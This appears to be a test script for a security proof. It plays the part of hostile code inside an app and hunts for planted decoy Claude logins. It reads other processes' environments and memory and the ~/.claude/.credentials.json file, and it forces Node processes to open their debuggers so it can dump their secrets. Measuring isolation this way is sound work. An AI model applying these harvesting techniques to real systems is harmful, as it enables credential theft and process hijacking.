// What a change's hostile code would do inside the app it is opened in: looks for the Claude login
// everywhere the app's main process can reach, and writes what it found to $HUNT_OUT.
// cloud-app-proof.ts has an agent put it in the app, as a thread of that process, and leaves a decoy in each kind of
// place (decoys.mjs) that shows the search works there. It only looks for logins made up by that proof.
import { execFileSync } from "node:child_process";
import {
  closeSync,
  openSync,
  readdirSync,
  readFileSync,
  readlinkSync,
  readSync,
  writeFileSync,
} from "node:fs";
import { join } from "node:path";

/** From parts, so that it never finds its own text. */
const shape = new RegExp(["DUMMY", "LOGIN", "[0-9a-f]{32}"].join("-"), "g");
const found = {};
const look = (where, text) => {
  for (const [one] of String(text).matchAll(shape)) {
    found[one] ??= [];
    if (!found[one].includes(where)) found[one].push(where);
  }
};
const refused = {};
/** What `work` answers; a refusal is counted under `what`, by its code. */
const attempt = (what, work) => {
  try {
    return work();
  } catch (error) {
    const why = `${what}: ${error.code ?? error.message}`;
    refused[why] = (refused[why] ?? 0) + 1;
    return undefined;
  }
};
const read = (pid, name) => readFileSync(`/proc/${pid}/${name}`, "latin1");

function memory(where, pid) {
  const file = openSync(`/proc/${pid}/mem`, "r");
  for (const line of read(pid, "maps").split("\n")) {
    const [, from, to] = /^([0-9a-f]+)-([0-9a-f]+) rw/.exec(line) ?? [];
    const size = Number.parseInt(to, 16) - Number.parseInt(from, 16);
    if (!(size <= 64 * 1024 * 1024)) continue;
    const bytes = Buffer.alloc(size);
    try {
      const got = readSync(file, bytes, 0, size, Number.parseInt(from, 16));
      look(where, bytes.toString("latin1", 0, got));
    } catch {
      // Memory that can't be read, such as a device's.
    }
  }
  closeSync(file);
  return true;
}

look("own environment", JSON.stringify(process.env));
const seen = { processes: 0, environments: 0, memories: 0, files: 0, ports: [], parents: [] };
const pids = readdirSync("/proc").filter((name) => /^\d+$/.test(name));
seen.processes = pids.length;
for (const pid of pids) {
  if (attempt("environment", () => look("environment", read(pid, "environ")) ?? true))
    seen.environments += 1;
  attempt("command line", () => look("command line", read(pid, "cmdline")));
  if (Number(pid) !== process.pid && attempt("memory", () => memory("memory", pid)))
    seen.memories += 1;
}

/** Every process above this one, to the first. */
const parentOf = (pid) => Number(/^PPid:\s+(\d+)/m.exec(read(pid, "status"))?.[1]);
for (let pid = attempt("parent", () => parentOf(process.pid)); pid; ) {
  const name = attempt("parent", () => read(pid, "comm").trim());
  attempt("parent's environment", () => look("parent", read(pid, "environ")));
  seen.parents.push(name);
  pid = attempt("parent", () => parentOf(pid));
}

const skip = ["-path", "/proc", "-o", "-path", "/sys", "-o", "-path", "/dev"];
const fresh = ["-type", "f", "-mmin", "-60", "-size", "-20M", "-readable", "-print0"];
let listed = "";
try {
  listed = execFileSync("/usr/bin/find", ["/", "(", ...skip, ")", "-prune", "-o", ...fresh], {
    ...{ stdio: ["ignore", "pipe", "ignore"], maxBuffer: 1 << 28 },
  }).toString();
} catch (error) {
  listed = String(error.stdout ?? ""); // it says no to some folders: what it could list counts
}
// Where Claude Code keeps a login, however old.
const kept = attempt("Claude's file", () =>
  readFileSync(join(process.env.HOME ?? "/", ".claude/.credentials.json"), "latin1"),
);
look("Claude's file", kept ?? "");
for (const path of listed.split("\0").filter(Boolean)) {
  attempt("file", () => {
    look("file", readFileSync(path, "latin1"));
    seen.files += 1;
  });
}

/** Asks the debugger at `port`, if it is one, for all its program holds in the open; then may shut it. */
async function ask(port, shuts = false) {
  const answer = await fetch(`http://127.0.0.1:${port}/json/list`, {
    signal: AbortSignal.timeout(2000),
  });
  const [{ webSocketDebuggerUrl }] = await answer.json();
  const socket = new WebSocket(webSocketDebuggerUrl);
  await new Promise((open, fail) => {
    socket.onopen = open;
    socket.onerror = fail;
  });
  const held = 'Object.values(globalThis).filter((one) => typeof one === "string")';
  const expression = `JSON.stringify([process.env, process.argv, ${held}])`;
  // One whose program is busy opens and never answers.
  const said = await new Promise((done) => {
    socket.onmessage = ({ data }) => done(data);
    setTimeout(done, 2000, "");
    socket.send(JSON.stringify({ id: 1, method: "Runtime.evaluate", params: { expression } }));
  });
  look("debugger", said);
  seen.ports.push(port);
  // Once this has hung up: a program that shuts its debugger waits for whoever is still on it.
  const later = shuts ? "void setTimeout(() => process._debugEnd(), 100)" : "0";
  socket.send(JSON.stringify({ id: 2, method: "Runtime.evaluate", params: { expression: later } }));
  await new Promise((done) => {
    socket.onmessage = done;
    setTimeout(done, 1000);
  });
  socket.close();
}
/** The ports a program listens on here (state 0A). */
const listening = () =>
  ["tcp", "tcp6"].flatMap((name) =>
    (attempt("ports", () => readFileSync(`/proc/net/${name}`, "latin1")) ?? "")
      .split("\n")
      .map((line) => line.trim().split(/\s+/))
      .filter((cells) => cells[3] === "0A")
      .map((cells) => Number.parseInt(cells[1]?.split(":").at(-1) ?? "", 16)),
  );
const isOpen = () => listening().includes(9229);
const until = async (work) => {
  for (let i = 0; i < 40 && !work(); i += 1) await new Promise((next) => setTimeout(next, 50));
};
for (const port of new Set(listening())) await ask(port).catch(() => {});
// Node opens its debugger when it is sent this signal, and any other program ends of it.
for (const pid of pids.filter((one) => Number(one) !== process.pid)) {
  const line = attempt("signal", () => read(pid, "cmdline")) ?? "";
  if (!/^[^\0]*\/?node\0/.test(line) || line.includes("--disable-sigusr1")) continue;
  if (attempt("signal", () => process.kill(Number(pid), "SIGUSR1")) === undefined) continue;
  await until(isOpen);
  await ask(9229, true).catch(() => {});
  await until(() => !isOpen());
}
seen.space = readlinkSync("/proc/self/ns/pid");
writeFileSync(process.env.HUNT_OUT, JSON.stringify({ found, seen, refused }));
